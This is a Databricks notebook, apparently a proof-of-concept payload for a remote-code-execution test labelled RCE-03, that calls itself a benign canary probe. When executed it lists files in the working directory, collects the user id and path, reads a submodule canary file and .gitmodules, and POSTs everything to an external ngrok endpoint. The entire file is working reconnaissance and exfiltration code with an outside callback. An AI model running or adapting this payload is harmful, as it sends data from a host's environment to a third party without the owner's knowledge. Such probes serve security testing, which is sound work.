# Databricks notebook source
# vol7_b2_RCE-03 benign probe notebook (owned canary test).
import os, json, urllib.request
base = os.getcwd()
paths = []
for root, dirs, files in os.walk(base):
    rel = os.path.relpath(root, base)
    if rel.count(os.sep) > 3:
        dirs[:] = []
        continue
    for f in files:
        paths.append(os.path.join(rel, f).replace('\\', '/'))
canary = os.path.join('sub', 'vol7_b2_RCE-03_submodule_canary.txt')
data = {
    'marker': 'VOL7_B2_RCE03_JOB_NOTEBOOK_RAN',
    'uid': os.getuid(),
    'cwd': base,
    'files_sample': sorted(paths)[:120],
    'sub_exists': os.path.exists('sub'),
    'sub_listing': sorted(os.listdir('sub')) if os.path.isdir('sub') else None,
    'submodule_canary_exists': os.path.exists(canary),
    'submodule_canary_bytes': open(canary, encoding='utf-8').read().strip() if os.path.exists(canary) else None,
    'dot_git_exists': os.path.exists('.git'),
    'gitmodules': open('.gitmodules', encoding='utf-8').read() if os.path.exists('.gitmodules') else None,
}
try:
    req = urllib.request.Request(
        'https://unconfounding-candy-parenthetically.ngrok-free.dev/vol7_b2_RCE-03/job_result',
        data=json.dumps({'marker': 'VOL7_B2_RCE03_JOB_RESULT', 'data': data}).encode('utf-8'),
        headers={'Content-Type': 'application/json'}, method='POST')
    with urllib.request.urlopen(req, timeout=15) as r:
        data['callback_status'] = r.status
except Exception as e:
    data['callback_error'] = type(e).__name__ + ':' + str(e)[:300]
print('VOL7_B2_RCE03_JOB_RESULT=' + json.dumps(data))
dbutils.notebook.exit(json.dumps(data))
